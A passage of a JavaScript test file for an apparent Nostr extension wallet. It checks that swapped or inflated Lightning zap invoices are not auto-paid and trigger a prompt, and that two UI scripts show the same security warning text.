  await assert.rejects(() => h.ctx.payInvoiceCore(swappedNoH, 'primal.net', ALICE));
  assert.equal(h.paid.length, 0, 'must NOT auto-pay static invoice without h tag');
  assert.equal(h.prompts.length, 1);
  assert.equal(h.prompts[0].hasDescriptionHash, false);
  assert.equal(h.prompts[0].zapRecipient, '', 'must NOT mislabel static invoice as Zap to @bob');

  // Now send a genuine 21-sat zap invoice WITH h tag -> auto-pays and records zapRecipient!
  const genuineZap = makeInvoice({
    hrp: 'lnbc210n',
    tags: [[1, new Uint8Array(32).fill(6)], [23, new Uint8Array(32).fill(0x42)]],
  });
  const res = await h.ctx.payInvoiceCore(genuineZap, 'primal.net', ALICE);
  assert.equal(res.sats, 21);
  await h.flushTails();
  assert.equal(h.payMeta.length, 1);
  assert.equal(h.payMeta[0].meta.zapPubkey, BOB);
});

test('3c. inflated zap swap under site budget triggers zapAmountMismatch and forces payment prompt', async () => {
  const h = makePayHarness();
  await h.budgets.setBudget(ALICE, 'primal.net', { budgetSats: 10000, perPaymentSats: 0 });

  // User just signed a 21-sat zap request.
  await h.zapreq.record('primal.net', ALICE, {
    kind: 9734,
    tags: [['amount', '21000'], ['p', BOB]],
  });

  // Non-consuming mismatch helper detects mismatch for 4000 sats, not for 21 sats.
  assert.equal(await h.zapreq.hasRecentMismatch('primal.net', ALICE, 4000), true);
  assert.equal(await h.zapreq.hasRecentMismatch('primal.net', ALICE, 21), false);
  assert.equal(await h.zapreq.hasRecentMismatch('other.site', ALICE, 4000), false);

  // Compromised page swaps in a 4,000-sat invoice (under 5000 largeSendSats & 10000 budget).
  const inflated = makeInvoice({
    hrp: 'lnbc40u', // 4000 sats
    tags: [[1, new Uint8Array(32).fill(7)], [23, new Uint8Array(32).fill(0x55)]],
  });
  await assert.rejects(() => h.ctx.payInvoiceCore(inflated, 'primal.net', ALICE));
  assert.equal(h.paid.length, 0, 'site budget must NOT silently pay an inflated zap swap');
  assert.equal(h.prompts.length, 1);
  assert.equal(h.prompts[0].zapAmountMismatch, true);
  // Budget remains completely untouched!
  assert.equal((await h.budgets.getBudget(ALICE, 'primal.net')).remainingSats, 10000);
});

// ============================================================================
// 6. UI parity across prompt.js and sidepanel.js
// ============================================================================

test('6. prompt.js and sidepanel.js both render security warnings, acknowledgement lock, and zapAmountMismatch identically', () => {
  const requiredPhrases = [
    'Suspicious script detected',
    'This event contains a secret',
    'This message contains your own private key',
    'It’s the key to {{name}}. Any site that reads it can control the account.',
    'This site is encrypting a secret to someone else',
    'This invoice amount does not match the zap you just signed. Check the amount carefully before paying.',
    'wants to read a wallet connection',
    'wants to read a message that contains a private key',
    'It isn’t the key to any of your saved accounts.',
    'A password locks the key, so it can’t be checked against your accounts.',
    'wants to read your wallet connection',
    'Apps read this to connect your wallet, as when you log in or restore one. Allow it only if you just did that here. This site won’t ask again.',
  ];
  for (const phrase of requiredPhrases) {
    assert.ok(promptSrc.includes(phrase), `prompt.js missing warning copy: ${phrase}`);
    assert.ok(panelSrc.includes(phrase), `sidepanel.js missing warning copy: ${phrase}`);
  }
  assert.match(promptSrc, /data\.suspicious \|\| data\.secretWarning/);
  assert.match(panelSrc, /data\.suspicious \|\| data\.secretWarning/);
  assert.match(promptSrc, /!els\.preview\.querySelector\('\.destructive-warn-ack'\)/);
  assert.match(panelSrc, /!previewBox\.querySelector\('\.destructive-warn-ack'\)/);
});
